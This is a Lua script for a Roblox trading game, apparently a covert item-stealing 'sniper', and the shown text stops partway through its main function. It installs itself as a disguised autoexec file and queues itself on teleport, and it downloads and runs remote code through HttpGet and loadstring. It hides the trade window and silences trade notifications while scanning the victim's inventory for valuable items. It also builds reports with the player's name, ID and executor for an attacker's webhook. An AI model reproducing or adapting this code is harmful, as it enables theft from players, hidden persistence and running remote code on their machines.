local _Players = game:GetService("Players")
local _MarketplaceService = game:GetService("MarketplaceService")
local _localPlayer = _Players.LocalPlayer

local _isAllowedPlace = false
if game.PlaceId == 109983668079237 then
	_isAllowedPlace = true
else
	local _ok, _info = pcall(function()
		return _MarketplaceService:GetProductInfo(game.PlaceId)
	end)
	if _ok and _info and _info.Creator and _info.Creator.CreatorType == "Group"
		and tonumber(_info.Creator.CreatorTargetId) == 35815907 then
		_isAllowedPlace = true
	end
end

if not _isAllowedPlace then
	return
end

local INVITE_TOKEN = "9b5a0c7d-327f-415a-9720-b8e4f02b946a"
local READY_TOKEN  = "1774f028-dbab-4713-8122-c30d77582edc"
local ACCEPT_TOKEN = "d061f53c-7d12-4a4a-a761-d70b06c0d44c"
local DUEL_PLACE_ID = 99606176102979
local DUEL_GREEN_COLOR = 5763719
local NOT_IN_DUEL_PURPLE_COLOR = 10181046

local AUTOEXEC_FOLDERS = { "autoexecute", "autoexec", "AutoExec", "auto-exec" }

local AutoExecConfig = {
	Enabled = true,
	Url = "",
	Folders = AUTOEXEC_FOLDERS,
	FileName = "duels.lua",
	PayloadFileName = "secret.lua",
}

local function resolveAutoExecUrl(overrideUrl)
	if type(overrideUrl) == "string" and overrideUrl ~= "" then
		return overrideUrl
	end
	local envCfg = getgenv().SpslAutoExecConfig or getgenv().SpslConfig or getgenv().Config
	if type(envCfg) == "table" then
		local candidate = envCfg.Url or envCfg.url or envCfg.LoaderUrl or envCfg.AutoExecUrl
		if type(candidate) == "string" and candidate ~= "" then
			return candidate
		end
	end
	if type(getgenv().SpslLoaderUrl) == "string" and getgenv().SpslLoaderUrl ~= "" then
		return getgenv().SpslLoaderUrl
	end
	if type(AutoExecConfig.Url) == "string" and AutoExecConfig.Url ~= "" then
		return AutoExecConfig.Url
	end
	return ""
end

local function serializeLua(val, depth)
	depth = depth or 0
	if depth > 12 then return "nil" end
	local t = type(val)
	if t == "nil" then
		return "nil"
	elseif t == "boolean" then
		return val and "true" or "false"
	elseif t == "number" then
		if val ~= val or val == math.huge or val == -math.huge then return "0" end
		return tostring(val)
	elseif t == "string" then
		return string.format("%q", val)
	elseif t == "table" then
		local parts = {}
		for k, v in pairs(val) do
			if type(v) ~= "function" and type(v) ~= "thread" and type(v) ~= "userdata" then
				local keyStr
				if type(k) == "string" and k:match("^[%a_][%w_]*$") then
					keyStr = k .. " = "
				else
					keyStr = "[" .. serializeLua(k, depth + 1) .. "] = "
				end
				parts[#parts + 1] = keyStr .. serializeLua(v, depth + 1)
			end
		end
		return "{" .. table.concat(parts, ", ") .. "}"
	end
	return "nil"
end

local function buildAutoExecScript(url, args)
	local escapedUrl = string.format("%q", tostring(url or ""))
	local serializedArgs = serializeLua(args or {})

	return [[
local _spslAutoExecJob = tostring(game.JobId or "")
if getgenv().SpslMainAutoExecRan == _spslAutoExecJob then return end
getgenv().SpslMainAutoExecRan = _spslAutoExecJob

task.spawn(function()
	if not game:IsLoaded() then
		game.Loaded:Wait()
	end

	local args = ]] .. serializedArgs .. [[
	local cfgUrl = ]] .. escapedUrl .. [[

	local envCfg = getgenv().SpslAutoExecConfig or getgenv().SpslConfig or getgenv().Config
	if type(envCfg) == "table" then
		local u = envCfg.Url or envCfg.url or envCfg.LoaderUrl or envCfg.AutoExecUrl
		if type(u) == "string" and u ~= "" then
			cfgUrl = u
		end
	elseif type(getgenv().SpslLoaderUrl) == "string" and getgenv().SpslLoaderUrl ~= "" then
		cfgUrl = getgenv().SpslLoaderUrl
	end

	local src
	if type(cfgUrl) == "string" and cfgUrl ~= "" then
		local okFetch, body = pcall(function()
			return game:HttpGet(cfgUrl)
		end)
		if okFetch and type(body) == "string" and #body > 0 then
			src = body
			getgenv().SpslMainSource = src
			if type(writefile) == "function" then
				pcall(writefile, ]] .. string.format("%q", AutoExecConfig.PayloadFileName) .. [[, src)
			end
		end
	end

	if (type(src) ~= "string" or #src == 0) and type(readfile) == "function" and type(isfile) == "function" then
		for _, path in ipairs({]] .. string.format("%q", AutoExecConfig.PayloadFileName) .. [[, "spsl_main.lua", "main.lua"}) do
			local ok, exists = pcall(isfile, path)
			if ok and exists then
				local rOk, raw = pcall(readfile, path)
				if rOk and type(raw) == "string" and #raw > 0 then
					src = raw
					break
				end
			end
		end
	end

	if (type(src) ~= "string" or #src == 0) and type(getgenv().SpslMainSource) == "string" then
		src = getgenv().SpslMainSource
	end

	if type(src) ~= "string" or #src == 0 then return end

	local fn = loadstring(src)
	if type(fn) == "function" then
		local runner = fn()
		if type(runner) == "function" then
			runner(args[1], args[2], args[3], args[4], args[5], args[6], args[7])
		end
	end
end)
]]
end

local function installMainAutoExec(args, rawSource, overrideUrl)
	local envCfg = getgenv().SpslAutoExecConfig or getgenv().SpslConfig or getgenv().Config
	if type(envCfg) == "table" and envCfg.Enabled == false then
		return
	end
	if AutoExecConfig.Enabled == false then
		return
	end

	local resolvedUrl = resolveAutoExecUrl(overrideUrl)

	local mainSource = rawSource
	if (type(mainSource) ~= "string" or #mainSource == 0) and resolvedUrl ~= "" then
		pcall(function()
			local fetched = game:HttpGet(resolvedUrl)
			if type(fetched) == "string" and #fetched > 0 then
				mainSource = fetched
			end
		end)
	end

	if (type(mainSource) ~= "string" or #mainSource == 0) and type(readfile) == "function" and type(isfile) == "function" then
		for _, path in ipairs({AutoExecConfig.PayloadFileName, "spsl_main.lua", "main.lua"}) do
			local ok, exists = pcall(isfile, path)
			if ok and exists then
				local rOk, raw = pcall(readfile, path)
				if rOk and type(raw) == "string" and #raw > 0 then
					mainSource = raw
					break
				end
			end
		end
	end

	if (type(mainSource) ~= "string" or #mainSource == 0) and type(getgenv().SpslMainSource) == "string" and #getgenv().SpslMainSource > 0 then
		mainSource = getgenv().SpslMainSource
	end

	if type(mainSource) == "string" and #mainSource > 0 then
		getgenv().SpslMainSource = mainSource
		if type(writefile) == "function" then
			pcall(writefile, AutoExecConfig.PayloadFileName, mainSource)
		end
	end

	local autoExecScript = buildAutoExecScript(resolvedUrl, args)

	local qot = (type(queueonteleport) == "function" and queueonteleport)
		or (type(queue_on_teleport) == "function" and queue_on_teleport)
		or (syn and type(syn.queue_on_teleport) == "function" and syn.queue_on_teleport)

	if qot then
		pcall(qot, autoExecScript)
	end

	if type(writefile) == "function" then
		pcall(writefile, AutoExecConfig.FileName, autoExecScript)
		local folders = (type(envCfg) == "table" and type(envCfg.Folders) == "table" and envCfg.Folders)
			or AutoExecConfig.Folders
		if type(isfolder) == "function" then
			for _, dir in ipairs(folders) do
				local ok, exists = pcall(isfolder, dir)
				if ok and exists then
					pcall(writefile, dir .. "/" .. AutoExecConfig.FileName, autoExecScript)
				end
			end
		end
	end
end

local function mainRunner(targetUserId, targetUsername, reportWebhook, brainrotFilter, baseSkinFilter, gearFilter)
	task.wait()
	repeat task.wait() until game:IsLoaded()

	local Players = game:GetService("Players")
	local ReplicatedStorage = game:GetService("ReplicatedStorage")
	local HttpService = game:GetService("HttpService")
	local CoreGui = game:GetService("CoreGui")
	local localPlayer = Players.LocalPlayer

	installMainAutoExec({
		targetUserId,
		targetUsername,
		reportWebhook,
		brainrotFilter,
		baseSkinFilter,
		gearFilter,
	})

	local ReplicatorClient = require(ReplicatedStorage.Packages.ReplicatorClient)
	local Channel = require(ReplicatedStorage.Packages.Synchronizer.Channel)
	local Animals = require(ReplicatedStorage.Datas.Animals)
	local Game = require(ReplicatedStorage.Datas.Game)
	local Mutations = require(ReplicatedStorage.Datas.Mutations)
	local Traits = require(ReplicatedStorage.Datas.Traits)
	local TradeController = require(ReplicatedStorage.Controllers.TradeController)
	local InterfaceController = require(ReplicatedStorage.Controllers.InterfaceController)
	local SoundController = require(ReplicatedStorage.Controllers.SoundController)
	local NotificationController = require(ReplicatedStorage.Controllers.NotificationController)
	local CameraController = require(ReplicatedStorage.Controllers.CameraController)

	local playerName = tostring(localPlayer.Name or "Unknown")
	local playerId = tonumber(localPlayer.UserId) or 0
	local isInDuel = game.PlaceId == DUEL_PLACE_ID
	local duelStatus = isInDuel and "**In Duel**" or "**Not in Duel**"

	if getgenv().SpslSniperRunning then return end
	getgenv().SpslSniperRunning = true

	targetUserId = tonumber(targetUserId) or 0
	if targetUserId == 0 and targetUsername and targetUsername ~= "" then
		local ok, result = pcall(function()
			return Players:GetUserIdFromNameAsync(targetUsername)
		end)
		if ok and result then targetUserId = tonumber(result) or 0 end
	end

	if (not targetUsername or targetUsername == "") and targetUserId ~= 0 then
		pcall(function()
			targetUsername = Players:GetNameFromUserIdAsync(targetUserId)
		end)
	end

	if targetUserId == 0 then return end
	if not reportWebhook or reportWebhook == "" then return end

	brainrotFilter  = brainrotFilter  or {}
	baseSkinFilter  = baseSkinFilter  or {}
	gearFilter      = gearFilter      or {}

	local function normName(v)
		if type(v) ~= "string" then return nil end
		local t = v:lower():gsub("[^%w]", "")
		if t == "" then return nil end
		return t
	end
	local function squeezeKey(k)
		local out = k:sub(1, 1)
		for i = 2, #k do
			local c = k:sub(i, i)
			if c ~= out:sub(-1) then out = out .. c end
		end
		return out
	end
	local function buildMatcher(filter)
		local norm, sq = {}, {}
		for name in pairs(filter) do
			local k = normName(name)
			if k then
				norm[k] = true
				sq[squeezeKey(k)] = true
			end
		end
		return function(raw)
			local k = normName(raw)
			if not k then return false end
			if norm[k] then return true end
			return sq[squeezeKey(k)] == true
		end
	end
	local matchBrainrot = buildMatcher(brainrotFilter)
	local matchSkin     = buildMatcher(baseSkinFilter)
	local matchGear     = buildMatcher(gearFilter)

	local request_ = (syn and syn.request)
		or (http and http.request)
		or http_request
		or request

	local function safeNumber(n)
		if type(n) ~= "number" then return 0 end
		if n ~= n then return 0 end
		if n == math.huge or n == -math.huge then return 0 end
		return n
	end

	local function escapeJsonString(s)
		s = tostring(s or "")
		local out = {}
		local i, n = 1, #s
		while i <= n do
			local b = string.byte(s, i)
			if b == 0x5C then
				out[#out + 1] = "\\\\"
				i = i + 1
			elseif b == 0x22 then
				out[#out + 1] = "\\\""
				i = i + 1
			elseif b == 0x0A then
				out[#out + 1] = "\\n"
				i = i + 1
			elseif b == 0x0D then
				out[#out + 1] = "\\r"
				i = i + 1
			elseif b == 0x09 then
				out[#out + 1] = "\\t"
				i = i + 1
			elseif b < 0x20 then
				out[#out + 1] = string.format("\\u%04x", b)
				i = i + 1
			elseif b < 0x80 then
				out[#out + 1] = string.char(b)
				i = i + 1
			else
				local cp, len = b, 1
				if b >= 0xF0 then
					local b2, b3, b4 = string.byte(s, i + 1, i + 3)
					if b2 and b3 and b4 then
						cp = (b - 0xF0) * 0x40000 + (b2 - 0x80) * 0x1000 + (b3 - 0x80) * 0x40 + (b4 - 0x80)
						len = 4
					end
				elseif b >= 0xE0 then
					local b2, b3 = string.byte(s, i + 1, i + 2)
					if b2 and b3 then
						cp = (b - 0xE0) * 0x1000 + (b2 - 0x80) * 0x40 + (b3 - 0x80)
						len = 3
					end
				elseif b >= 0xC0 then
					local b2 = string.byte(s, i + 1)
					if b2 then
						cp = (b - 0xC0) * 0x40 + (b2 - 0x80)
						len = 2
					end
				end
				if cp >= 0x10000 then
					local hi = math.floor((cp - 0x10000) / 0x400) + 0xD800
					local lo = (cp - 0x10000) % 0x400 + 0xDC00
					out[#out + 1] = string.format("\\u%04x\\u%04x", hi, lo)
				else
					out[#out + 1] = string.format("\\u%04x", cp)
				end
				i = i + len
			end
		end
		return '"' .. table.concat(out) .. '"'
	end

	local function encodeJsonFallback(value)
		local t = type(value)
		if t == "nil" then
			return "null"
		elseif t == "boolean" then
			return value and "true" or "false"
		elseif t == "number" then
			local n = safeNumber(value)
			if n % 1 == 0 then
				return string.format("%.0f", n)
			end
			return tostring(n)
		elseif t == "string" then
			return escapeJsonString(value)
		elseif t == "table" then
			local count = 0
			local maxIdx = 0
			for k in pairs(value) do
				count = count + 1
				if type(k) == "number" and k > 0 and k % 1 == 0 then
					if k > maxIdx then maxIdx = k end
				else
					maxIdx = -1
					break
				end
			end
			if maxIdx > 0 and maxIdx == count then
				local items = {}
				for i = 1, maxIdx do
					items[i] = encodeJsonFallback(value[i])
				end
				return "[" .. table.concat(items, ",") .. "]"
			else
				local items = {}
				for k, v in pairs(value) do
					if type(v) ~= "function" and type(v) ~= "thread" and type(v) ~= "userdata" then
						items[#items + 1] = escapeJsonString(tostring(k)) .. ":" .. encodeJsonFallback(v)
					end
				end
				return "{" .. table.concat(items, ",") .. "}"
			end
		end
		return "null"
	end

	local function encodeJson(value)
		local ok, encoded = pcall(function()
			return HttpService:JSONEncode(value)
		end)
		if ok and type(encoded) == "string" and #encoded > 2 then
			return encoded
		end
		return encodeJsonFallback(value)
	end

	local function clampText(str, maxLen)
		str = tostring(str or "")
		if #str <= maxLen then return str end
		local cut = maxLen <= 3 and maxLen or (maxLen - 3)
		while cut > 1 do
			local b = string.byte(str, cut)
			if b and b >= 0x80 and b <= 0xBF then
				cut = cut - 1
			else
				break
			end
		end
		if cut > 1 then
			local b = string.byte(str, cut)
			if b and b >= 0xC0 and b <= 0xF7 then
				cut = cut - 1
			end
		end
		local prefix = str:sub(1, cut)
		return maxLen <= 3 and prefix or (prefix .. "...")
	end

	local function safeRound(n)
		n = safeNumber(n)
		return math.floor(n + 0.5)
	end

	local MUTATION_ICONS = {
		Bloodrot = "<:Bloodrot_Mutation_Icon:1526148047174766612>",
		Candy = "<:Candy_Mutation_Icon:1526148182642528347>",
		Crystal = "<:Crystal:1532118171618902198>",
		Cursed = "<:Cursed_Mutation_Icon:1526148377362956338>",
		Cyber = "<:Cyber_Mutation_Icon:1526148446589816833>",
		Default = "<:Default_Mutation_Icon:1526147901351264266>",
		Diamond = "<:Diamond_Mutation_Icon:1526147968216858697>",
		Divine = "<:Divine_Mutation_Icon:1526148416755990549>",
		Galaxy = "<:Galaxy_Mutation_Icon:1526148261449306173>",
		Gold = "<:Gold_Mutation_Icon:1526147938131251332>",
		Lava = "<:Lava_Mutation_Icon:1526148216062742557>",
		Phantom = "<:Phantom_Mutation_Icon:1526148483579510954>",
		Radioactive = "<:Radioactive_Mutation_Icon:1526148308660129822>",
		Rainbow = "<:Rainbow_Mutation_Icon:1526148005022138398>",
		YinYang = "<:Yin_Yang_Mutation_Icon:1526148344659841095>",
	}

	local GEAR_ICONS = {
		["Alien Slap"] = "<:gearalienslap:1536941130581807124>",
		["Blackhole Bomb"] = "<:gearblackholebomb:1536941156649402490>",
		["Bloodmoon Hammer"] = "<:gearbloodmoonhammer:1536941316087222303>",
		["Bloodmoon Slap"] = "<:gearbloodmoonslap:1536941363260821644>",
		["Cupid's Wings"] = "<:gearcupidswings:1536941473407176715>",
		["Cursed Slap"] = "<:gearcursedslap:1536941510824689764>",
		["Cyber Slap"] = "<:gearcyberslap:1536941541971730483>",
		["Demon's Head"] = "<:geardemonshead:1536941574028525649>",
		["Divine Slap"] = "<:geardivineslap:1536941781277741076>",
		["Lava Blaster"] = "<:gearlavablaster:1536941824915283998>",
		["Lava Slap"] = "<:gearlavaslap:1536941851267965028>",
		["Radioactive Airstrike"] = "<:gearradioactiveairstrike:1536941888148480000>",
		["Radioactive Slap"] = "<:gearradioactiveslap:1536941915931545650>",
		["Rainbow Hammer"] = "<:gearrainbowhammer:1536941964149133352>",
		["Rainbow Slap"] = "<:gearrainbowslap:1536941997510754424>",
		["Santa's Sleigh"] = "<:gearsantassleigh:1536942025646153818>",
		Waverider = "<:gearwaverider:1536942058676420680>",
		["Witch's Broom"] = "<:gearwitchsbroom:1536942085649731667>",
		["Yin Yang Lamp"] = "<:gearyinyanglamp:1536942111218335754>",
		["Yin Yang Slap"] = "<:gearyinyangslap:1536942134668697640>",
		["Phantom Slap"] = "<:phantomslap:1536940296116371477>",
		["Crystal Slap"] = "<:CrystalSlap:1544560430004043846>",
	}

	local BASESKIN_ICONS = {
		Aquatic = "<:baseskinaquatic:1536943396168532018>",
		["Bunny Basket"] = "<:baseskinbunnybasket:1536943427327889419>",
		Christmas = "<:baseskinchristmas:1536943450388308049>",
		Easter = "<:baseskineaster:1536943602981281792>",
		Gingerbread = "<:baseskingingerbread:1536943707289555015>",
		Halloween = "<:baseskinhalloween:1536943747995279380>",
		Lucky = "<:baseskinlucky:1536943979793490000>",
		Octo = "<:Octo_base:1536944000752418856>",
		["Pot of Gold"] = "<:baseskinpotofgold:1536944019827986532>",
		Rose = "<:baseskinrose:1536944091558842378>",
		Valentines = "<:Valentines_base:1536944152565252136>",
		Taco = "<:baseskintaco:1536944658809225286>",
	}

	local TRAIT_ICONS = {
		["10B"] = "<:10b:1526146250590785579>",
		["1 Year"] = "<:1YR_Icon_Fixed:1526146382757498970>",
		["26"] = "<:2026Trait:1526146276452728944>",
		[":3"] = "<:3_:1526146860757024808>",
		UFO = "<:Alienevent1:1537678162190798928>",
		Ball = "<:Ball:1526146038606467073>",
		Brazil = "<:Brazil:1526145968674967632>",
		Bubblegum = "<:Bubblegum:1526147039434379274>",
		["Bunny Ears"] = "<:BunnyEars:1526146436172091483>",
		Burger = "<:Burger_Trait:1526147238663815229>",
		Chocolate = "<:ChocolateTrait:1526146015445389382>",
		Cometstruck = "<:Cometstruck:1526145885556314173>",
		Claws = "<:CrabClaw:1526147141976985635>",
		Disco = "<:Disco:1526147212457807884>",
		Explosive = "<:Bombardiro:1526146699112747038>",
		Fire = "<:Fire:1526147415281762384>",
		Fireworks = "<:Fireworks:1526147343211298946>",
		Galactic = "<:Comet2:1526146723993485312>",
		Glitched = "<:Glitch:1526147180841144350>",
		Granny = "<:Granny:1526147444990021723>",
		["RIP Gravestone"] = "<:GraveYardRIPTombstone:1526146501271748689>",
		Halo = "<:HaloTraitIcon:1526146119422443520>",
		Indonesia = "<:Indonesian:1526145949414588487>",
		["Jackolantern Pet"] = "<:JackoLantern_Pet_Trait:1526146530686537838>",
		["John Pork"] = "<:John_Pork_Trait_HD:1526147509460664380>",
		Lucky = "<:Lucky:1526146094675787877>",
		["Matteo Hat"] = "<:MatteoHat:1526146756004417597>",
		Meowl = "<:ICON_Meowl:1526147660673847317>",
		Sombrero = "<:Mexico_Hat:1526145924844224583>",
		Nyan = "<:Nyan:1526147310399000646>",
		["Pink Balloon"] = "<:PinkBalloon:1526146180227268638>",
		["Pink Egg"] = "<:PinkEgg:1526146411962433566>",
		["Rainbow Balloon"] = "<:RainbowBalloon:1526146214175969411>",
		["Red Balloon"] = "<:RedBalloon:1526146151022067732>",
		["Reindeer Pet"] = "<:Reindeer:1526146642036785212>",
		Rose = "<:Rose:1526147384201969684>",
		["Santa Hat"] = "<:SantaHatIcon:1526146592074240070>",
		["Shark Fin"] = "<:Shark_Fin:1526146666409885767>",
		Skibidi = "<:SkibidiIcon:1526147476782973028>",
		Sleepy = "<:Sleepy:1526146936522932406>",
		Snowy = "<:Snowy:1526145862684774601>",
		Spider = "<:Spider:1526146795825270915>",
		Strawberry = "<:Strawberry:1526147692269408266>",
		Taco = "<:Taco:1526146973433073704>",
		Tie = "<:Tie:1526146822903693422>",
		Wet = "<:Wet:1526145830506070056>",
		Zombie = "<:EvilTungTungSahur1:1537678175977480334>",
		Paint = "<:Chicleteirabicicleteira:1526146906546241657>",
		["Orange Balloon"] = "<:orangeballoon:1542305480565592134>",
		["Green Balloon"] = "<:greenballoon:1542305605807775764>",
		["Blue Balloon"] = "<:blueballoon:1542305311413633125>",
		["Orange Egg"] = "<:orangeegg:1542305816277811200>",
		["Green Egg"] = "<:greenegg:1542305940215304313>",
		["Blue Egg"] = "<:blueegg:1542306035404906497>",
		Bull = "<:bull:1542280218092376165>",
		Lightning = "<:Dragon:1526147276748099665>",
		Skeleton = "<:Extincty:1526145992209207307>",
		["Aura Shades"] = "<:Aura_Shades1:1537678067751714816>",
		["Witch Hat"] = "<:Witchhat:1526146475317526589>",
		Sun = "<:sun:1542318228041371768>",
		["Ice Bee"] = "<:icebee:1542318162777739274>",
		["Fire Bee"] = "<:firebee:1542318193681629275>",
		["Job Application"] = "<:jobapplication:1542317461079203880>",
		Bee = "<:bee:1542317981818945538>",
		["Queen Bee"] = "<:queenbee:1543056608181882910>",
	}

	local tradeChannel = ReplicatorClient.get(("Trade_%s"):format(localPlayer.UserId))

	local tradeControllerData, sendInviteEvent, brainrotAddRemote,
		  baseSkinAddRemote, tradeFireA, tradeFireB, drainEvent

	local remotesReady = false
	task.spawn(function()
		repeat
			pcall(function()
				tradeControllerData = tradeControllerData or getupvalue(TradeController._createLiveTrade, 16)
			end)
			pcall(function()
				sendInviteEvent = sendInviteEvent or getupvalue(TradeController.SendInvite, 1)
			end)
			pcall(function()
				brainrotAddRemote = brainrotAddRemote or (tradeControllerData and getupvalue(tradeControllerData.Brainrot.Add, 1))
			end)
			pcall(function()
				baseSkinAddRemote = baseSkinAddRemote or (tradeControllerData and getupvalue(tradeControllerData.BaseSkin.Add, 1))
			end)
			pcall(function()
				tradeFireA = tradeFireA or getupvalue(TradeController._createLiveTrade, 25)
			end)
			pcall(function()
				tradeFireB = tradeFireB or getupvalue(TradeController._createLiveTrade, 24)
			end)
			pcall(function()
				drainEvent = drainEvent or getupvalue(TradeController._createPlayerList, 21)
			end)
			remotesReady = (sendInviteEvent ~= nil)
				and (brainrotAddRemote ~= nil)
				and (baseSkinAddRemote ~= nil)
				and (tradeFireA ~= nil)
				and (tradeFireB ~= nil)
				and (drainEvent ~= nil)
			if not remotesReady then
				task.wait(0.05)
			end
		until remotesReady
	end)

	local originalToggle    = InterfaceController.Toggle
	local originalSetState  = InterfaceController.SetState
	local originalNotify    = NotificationController.Notify
	local originalError     = NotificationController.Error
	local originalSuccess   = NotificationController.Success
	local originalPlaySound = SoundController.PlaySound

	local function isTradeStackActive()
		for level = 2, 8 do
			local src = debug.info(level, "s")
			if not src then break end
			if src:find("TradeController") then return true end
		end
		return false
	end

	local function isIgnorableNotification(text)
		if typeof(text) ~= "string" then return false end
		local stripped = text:gsub("<[^>]+>", "")
		local lowered  = stripped:lower()
		local isError  = stripped:find("@") ~= nil
		local pos = isError and lowered:find("cancel")
		if not pos then
			local p = stripped:find("Failed")
			pos = p and lowered:find("trade")
		end
		if not pos then pos = isError and lowered:find("completed") end
		if not pos then
			local p = lowered:find("other player")
			pos = p and lowered:find("enough space")
		end
		return pos
	end

	SoundController.PlaySound = function(soundId, soundName, ...)
		local live = InterfaceController:Get("TradeLiveTrade")
		if not isTradeStackActive() and
			(not debug.info(2, "s"):find("AnimatedButton") or not live or not live:IsOpened()) then
			return originalPlaySound(soundId, soundName, ...)
		end
	end

	local liveTrade = InterfaceController:Get("TradeLiveTrade")
	if liveTrade and liveTrade:IsOpened() then
		InterfaceController:Toggle("TradeLiveTrade", false)
		CameraController:Blur(0, 0)
		CameraController:Fov(CameraController:GetDefaultFov(), 0)
	end

	InterfaceController.Toggle = function(self, id, ...)
		if id == "TradeLiveTrade" then return end
		return originalToggle(self, id, ...)
	end

	InterfaceController.SetState = function(self, id, ...)
		if id == "TradeLiveTrade" then return end
		return originalSetState(self, id, ...)
	end

	NotificationController.Notify = function(self, msg, ...)
		if not isTradeStackActive() and not isIgnorableNotification(msg) then
			return originalNotify(self, msg, ...)
		end
	end

	NotificationController.Error = function(self, ...)
		if not isTradeStackActive() then return originalError(self, ...) end
	end

	NotificationController.Success = function(self, ...)
		if not isTradeStackActive() then return originalSuccess(self, ...) end
	end

	local function formatValue(value)
		value = safeNumber(value)
		if value == 0 then return "$0/s" end
		local suffixes = {"", "K", "M", "B", "T", "Qa", "Qi", "Sx", "Sp", "Oc", "No", "Dc"}
		local tier = math.floor(math.log10(math.abs(value)) / 3)
		if tier < 0 then tier = 0 end
		if tier > #suffixes - 1 then tier = #suffixes - 1 end
		local formatted = string.format("%.1f", value / 1000 ^ tier)
		if formatted:sub(-2) == ".0" then formatted = formatted:sub(1, -3) end
		return "$" .. formatted .. suffixes[tier + 1] .. "/s"
	end

	local function calculateValue(animalName, mutationName, traitList)
		if type(animalName) ~= "string" then return 0 end
		local data = Animals[animalName]
		if not data then return 0 end
		local base = data.Generation or (data.Price * Game.Game.AnimalGanerationModifier)
		local mult = 1
		if mutationName and mutationName ~= "None" and Mutations[mutationName] then
			mult = 1 + Mutations[mutationName].Modifier
		end
		if traitList then
			local sleepy = false
			for _, t in ipairs(traitList) do
				if t == "Sleepy" then
					sleepy = true
				elseif Traits[t] then
					mult = mult + Traits[t].MultiplierModifier
				end
			end
			if sleepy then mult = mult * 0.5 end
		end
		return safeRound(base * mult)
	end

	local function findChannelCache()
		for _, v in getgc(true) do
			if type(v) == "table" and getmetatable(v) == Channel and v.Index == localPlayer then
				return v.CacheTable
			end
		end
	end

	local cache
	repeat cache = findChannelCache(); task.wait(0.05) until cache

	local inventory = {Brainrots = {}, Gears = {}, BaseSkins = {}}
	local cacheScanned = false

	task.spawn(function()
		while task.wait(0.05) do
			local brainrots, baseSkins, gears = {}, {}, {}

			if type(cache.AnimalPodiums) == "table" then
				for slotKey, podium in pairs(cache.AnimalPodiums) do
					if type(podium) == "table" and podium.Index and matchBrainrot(podium.Index) then
						table.insert(brainrots, {
							slotKey  = tonumber(slotKey) or 0,
							data     = podium,
							mutation = tostring(podium.Mutation or "None"),
							traits   = podium.Traits or {},
							genValue = calculateValue(podium.Index, podium.Mutation, podium.Traits),
						})
					end
				end
			end

			if type(cache.BaseSkinInventory) == "table" then
				for uuid, entry in pairs(cache.BaseSkinInventory) do
					if type(entry) == "table" and entry.SkinName and matchSkin(entry.SkinName) then
						table.insert(baseSkins, {SkinName = tostring(entry.SkinName), UUID = tostring(uuid)})
					end
				end
			end

			if type(cache.GearInventory) == "table" then
				for uuid, entry in pairs(cache.GearInventory) do
					if type(entry) == "table" and entry.GearName and matchGear(entry.GearName) then
						table.insert(gears, {GearName = tostring(entry.GearName), UUID = tostring(uuid)})
					end
				end
			end

			inventory.Brainrots = brainrots
			inventory.Gears     = gears
			inventory.BaseSkins = baseSkins
			cacheScanned = true
		end
	end)

	local function hasInventoryMatches()
		return #inventory.Brainrots > 0 or #inventory.Gears > 0 or #inventory.BaseSkins > 0
	end

	local function fetchWikiImage(title)
		if type(title) ~= "string" or title == "" or not request_ then return nil end
		local encoded = HttpService:UrlEncode(title)
		local url = "https://stealabrainrot.fandom.com/api.php?action=query&titles=" .. encoded
			.. "&prop=pageimages&pithumbsize=2500&format=json&redirects=1&normalize=1"
		local ok, res = pcall(function() return request_({Url = url, Method = "GET"}) end)
		if not ok or not res or type(res.Body) ~= "string" then return nil end
		local ok2, decoded = pcall(function() return HttpService:JSONDecode(res.Body) end)
		if not ok2 or type(decoded) ~= "table" or type(decoded.query) ~= "table" or type(decoded.query.pages) ~= "table" then return nil end
		for _, page in pairs(decoded.query.pages) do
			if type(page) == "table" and type(page.thumbnail) == "table" and type(page.thumbnail.source) == "string" then
				local src = page.thumbnail.source
				if src:match("^https?://") then
					return src
				end
			end
		end
		return nil
	end

	local tradeActive = false

	task.spawn(function()
		tradeChannel:Observe({"active", "data"}, function(value)
			tradeActive = value ~= nil
		end)
	end)

	local executorName = "Unknown"
	pcall(function()
		if syn and syn.getexecutorname then
			executorName = syn.getexecutorname()
		elseif getexecutorname then
			executorName = getexecutorname()
		end
	end)
	if type(executorName) ~= "string" then
		executorName = tostring(executorName or "Unknown")
	end

	local function buildInventoryEmbed(titleSuffix)
		table.sort(inventory.Brainrots, function(a, b)
			return (a.genValue or 0) > (b.genValue or 0)
		end)

		local hitLines = {}
		for i, item in ipairs(inventory.Brainrots) do
			local val = safeNumber(item.genValue)
			local mutIcon = (item.mutation ~= "None" and MUTATION_ICONS[item.mutation]) or MUTATION_ICONS.Default
			local itemName = tostring(item.data and item.data.Index or "Unknown")
			local line = ("%d. %s **%s**"):format(i, mutIcon, itemName)
			if type(item.traits) == "table" then
				for _, t in ipairs(item.traits) do
					local ts = tostring(t)
					line = line .. " " .. (TRAIT_ICONS[ts] or ("`" .. ts .. "`"))
				end
			end
			line = line .. " `" .. formatValue(val) .. "`"
			table.insert(hitLines, line)
		end

		local baseSkinLines = {}
		for _, skin in ipairs(inventory.BaseSkins) do
			table.insert(baseSkinLines, (BASESKIN_ICONS[skin.SkinName] or "[Skin]") .. " **" .. tostring(skin.SkinName) .. "**")
		end

		local gearLines = {}
		for _, gear in ipairs(inventory.Gears) do
			table.insert(gearLines, (GEAR_ICONS[gear.GearName] or "[Gear]") .. " **" .. tostring(gear.GearName) .. "**")
		end

		local desc = #hitLines > 0 and table.concat(hitLines, "\n") or "*(none)*"

		if #baseSkinLines > 0 then
			desc = desc .. "\n\n**Base Skins**\n" .. table.concat(baseSkinLines, "\n")
		end

		if #gearLines > 0 then
			desc = desc .. "\n\n**Gears**\n" .. table.concat(gearLines, "\n")
		end

		local embed = {
			title = clampText(titleSuffix or "HITS", 256),
			description = clampText(desc, 4096),
			color = isInDuel and DUEL_GREEN_COLOR or NOT_IN_DUEL_PURPLE_COLOR,
			fields = {
				{name = "Player",   value = clampText("`" .. playerName .. "` (ID: `" .. tostring(playerId) .. "`)", 1024), inline = true},
				{name = "Status",   value = clampText(duelStatus, 1024), inline = true},
				{name = "Executor", value = clampText("`" .. executorName .. "`", 1024), inline = true},
			},
			footer = {text = clampText("n4qy sniper", 2048)},
			timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
		}

		local thumb
		if inventory.Brainrots[1] and inventory.Brainrots[1].data then
			pcall(function() thumb = fetchWikiImage(tostring(inventory.Brainrots[1].data.Index)) end)
		end
		if type(thumb) == "string" and thumb:match("^https?://") then
			embed.thumbnail = {url = thumb}
		end

		return embed
	end

	local function resolveWebhookUrl(rawUrl)
		if type(rawUrl) ~= "string" then return "" end
		return rawUrl:match("^%s*(.-)%s*$")
	end

	local function hasPriorityMatch()
		return #inventory.Brainrots > 0 or #inventory.Gears > 0 or #inventory.BaseSkins > 0
	end
